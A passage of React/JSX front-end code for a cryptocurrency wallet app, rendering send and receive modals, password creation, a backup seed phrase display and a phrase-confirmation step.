                disabled={!sendAmount || !sendAddress}
                className="w-full bg-blue-600 hover:bg-blue-700 disabled:bg-gray-300 text-white py-4 rounded-lg font-medium"
              >
                Send
              </button>
            </div>
          </div>
        </div>
      )}

      {/* Receive Modal */}
      {showReceiveModal && (
        <div className="fixed inset-0 bg-black bg-opacity-50 z-50 flex items-end">
          <div className="bg-white w-full rounded-t-3xl p-6 animate-slide-up">
            <div className="flex items-center justify-between mb-6">
              <h2 className="text-lg font-semibold text-gray-900">Receive</h2>
              <button onClick={() => setShowReceiveModal(false)}>
                <X className="w-6 h-6 text-gray-500" />
              </button>
            </div>
            
            <div className="text-center space-y-6">
              <div>
                <div className="w-48 h-48 bg-gray-100 rounded-2xl mx-auto flex items-center justify-center mb-4">
                  <QrCode className="w-24 h-24 text-gray-400" />
                </div>
                <p className="text-sm text-gray-600">
                  Scan QR code to receive cryptocurrency
                </p>
              </div>
              
              <div>
                <label className="text-sm text-gray-600 mb-2 block text-left">Your Address</label>
                <div className="flex items-center space-x-2 p-3 bg-gray-50 rounded-lg">
                  <span className="flex-1 text-sm font-mono text-gray-900 truncate">
                    {walletAddress}
                  </span>
                  <button 
                    onClick={() => copyToClipboard(walletAddress)}
                    className="p-2 text-blue-600 hover:bg-blue-50 rounded"
                  >
                    <Copy className="w-5 h-5" />
                  </button>
                </div>
              </div>
              
              <div className="flex space-x-4">
                <button 
                  onClick={() => copyToClipboard(walletAddress)}
                  className="flex-1 bg-blue-600 hover:bg-blue-700 text-white py-3 rounded-lg font-medium flex items-center justify-center space-x-2"
                >
                  <Copy className="w-5 h-5" />
                  <span>Copy</span>
                </button>
                <button className="flex-1 bg-gray-100 hover:bg-gray-200 text-gray-700 py-3 rounded-lg font-medium flex items-center justify-center space-x-2">
                  <Share2 className="w-5 h-5" />
                  <span>Share</span>
                </button>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );

  const renderCreatePasswordStep = () => (
    <div className="min-h-screen bg-white flex flex-col">
      <div className="p-4 border-b border-gray-200">
        <div className="flex items-center justify-between">
          <button onClick={() => setCurrentStep("welcome")}>
            <ArrowLeft className="w-6 h-6 text-gray-700" />
          </button>
          <h1 className="font-semibold text-lg text-gray-800">Create Password</h1>
          <div className="w-6"></div>
        </div>
      </div>
      
      <div className="flex-1 p-6">
        <div className="mb-8">
          <div className="w-16 h-16 bg-blue-100 rounded-2xl flex items-center justify-center mb-4">
            <Shield className="w-8 h-8 text-blue-600" />
          </div>
          <h2 className="text-xl font-bold text-gray-800 mb-2">Secure your wallet</h2>
          <p className="text-gray-500">
            Create a password to protect your wallet. This password will be required each time you open the app.
          </p>
        </div>
        
        <div className="space-y-4">
          <div>
            <Label htmlFor="password" className="text-sm font-medium text-gray-700">
              Password
            </Label>
            <div className="relative mt-2">
              <Input
                id="password"
                type={showPassword ? "text" : "password"}
                placeholder="Enter password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="pr-12"
              />
              <button
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute right-3 top-3"
              >
                {showPassword ? (
                  <EyeOff className="w-4 h-4 text-gray-400" />
                ) : (
                  <Eye className="w-4 h-4 text-gray-400" />
                )}
              </button>
            </div>
          </div>
          
          <div>
            <Label htmlFor="confirm-password" className="text-sm font-medium text-gray-700">
              Confirm Password
            </Label>
            <Input
              id="confirm-password"
              type="password"
              placeholder="Confirm password"
              value={confirmPassword}
              onChange={(e) => setConfirmPassword(e.target.value)}
              className="mt-2"
            />
          </div>
        </div>
      </div>
      
      <div className="p-6">
        <Button 
          onClick={handlePasswordSubmit}
          disabled={!password || password !== confirmPassword}
          className="w-full bg-blue-600 hover:bg-blue-700 disabled:bg-gray-300 text-white py-4 rounded-2xl text-lg font-medium"
        >
          Continue
        </Button>
      </div>
    </div>
  );

  const renderBackupPhraseStep = () => (
    <div className="min-h-screen bg-white flex flex-col">
      <div className="p-4 border-b border-gray-200">
        <div className="flex items-center justify-between">
          <button onClick={() => setCurrentStep("create-password")}>
            <ArrowLeft className="w-6 h-6 text-gray-700" />
          </button>
          <h1 className="font-semibold text-lg text-gray-800">Backup Phrase</h1>
          <div className="w-6"></div>
        </div>
      </div>
      
      <div className="flex-1 p-6">
        <div className="mb-6">
          <div className="w-16 h-16 bg-orange-100 rounded-2xl flex items-center justify-center mb-4">
            <Wallet className="w-8 h-8 text-orange-600" />
          </div>
          <h2 className="text-xl font-bold text-gray-800 mb-2">Write down your backup phrase</h2>
          <p className="text-gray-500 text-sm">
            This is your seed phrase. Write it down on a paper and keep it in a safe place. You'll be asked to re-enter this phrase (in order) on the next step.
          </p>
        </div>
        
        <div className="bg-gray-50 rounded-2xl p-4 mb-6">
          <div className="grid grid-cols-2 gap-3">
            {backupPhrase.map((word, index) => (
              <div key={index} className="flex items-center space-x-2">
                <span className="text-gray-500 text-sm w-6">{index + 1}.</span>
                <span className="font-medium text-gray-800">{word}</span>
              </div>
            ))}
          </div>
        </div>
        
        <div className="bg-yellow-50 border border-yellow-200 rounded-2xl p-4">
          <p className="text-yellow-800 text-sm">
            <span className="font-medium">Warning:</span> Never share your backup phrase with anyone. It gives full access to your wallet.
          </p>
        </div>
      </div>
      
      <div className="p-6">
        <Button 
          onClick={handleBackupContinue}
          className="w-full bg-blue-600 hover:bg-blue-700 text-white py-4 rounded-2xl text-lg font-medium"
        >
          I've written it down
        </Button>
      </div>
    </div>
  );

  const renderVerifyPhraseStep = () => (
    <div className="min-h-screen bg-white flex flex-col">
      <div className="p-4 border-b border-gray-200">
        <div className="flex items-center justify-between">
          <button onClick={() => setCurrentStep("backup-phrase")}>
            <ArrowLeft className="w-6 h-6 text-gray-700" />
          </button>
          <h1 className="font-semibold text-lg text-gray-800">Confirm Phrase</h1>
          <div className="w-6"></div>
        </div>
      </div>
      
      <div className="flex-1 p-6">
        <div className="mb-6">
          <h2 className="text-xl font-bold text-gray-800 mb-2">Confirm your backup phrase</h2>
          <p className="text-gray-500 text-sm">
            Select each word in the order it was presented to you.
          </p>
        </div>
        
        <div className="mb-6">
          <div className="bg-gray-50 rounded-2xl p-4 min-h-[120px]">
            <div className="flex flex-wrap gap-2">
              {selectedWords.map((wordIndex, index) => (
                <div key={index} className="bg-blue-100 text-blue-800 px-3 py-2 rounded-xl text-sm">
                  {index + 1}. {shuffledWords[wordIndex]}
                </div>
              ))}
            </div>
          </div>
        </div>
        
        <div className="grid grid-cols-3 gap-2">
          {shuffledWords.map((word, index) => (
            <button
              key={index}
              onClick={() => handleWordSelect(index)}
              disabled={selectedWords.includes(index)}
              className={`p-3 rounded-xl text-sm font-medium border transition-colors ${
                selectedWords.includes(index)
                  ? "bg-gray-100 text-gray-400 border-gray-200"
                  : "bg-white text-gray-800 border-gray-300 hover:bg-gray-50"
              }`}
            >
              {word}
            </button>
          ))}
        </div>
      </div>
      
      <div className="p-6">
        <Button 
          onClick={handleVerifyComplete}
          disabled={selectedWords.length < 12}
          className="w-full bg-blue-600 hover:bg-blue-700 disabled:bg-gray-300 text-white py-4 rounded-2xl text-lg font-medium"
        >
          Confirm
        </Button>
      </div>
    </div>
  );

  const steps = {
    welcome: renderWelcomeStep,
    "import-wallet": renderImportWalletStep,
    "multi-coin-import": renderMultiCoinImportStep,
    "wallet-dashboard": renderWalletDashboard,
    "create-password": renderCreatePasswordStep,
    "backup-phrase": renderBackupPhraseStep,
    "verify-phrase": renderVerifyPhraseStep,
  };

  return steps[currentStep]();
}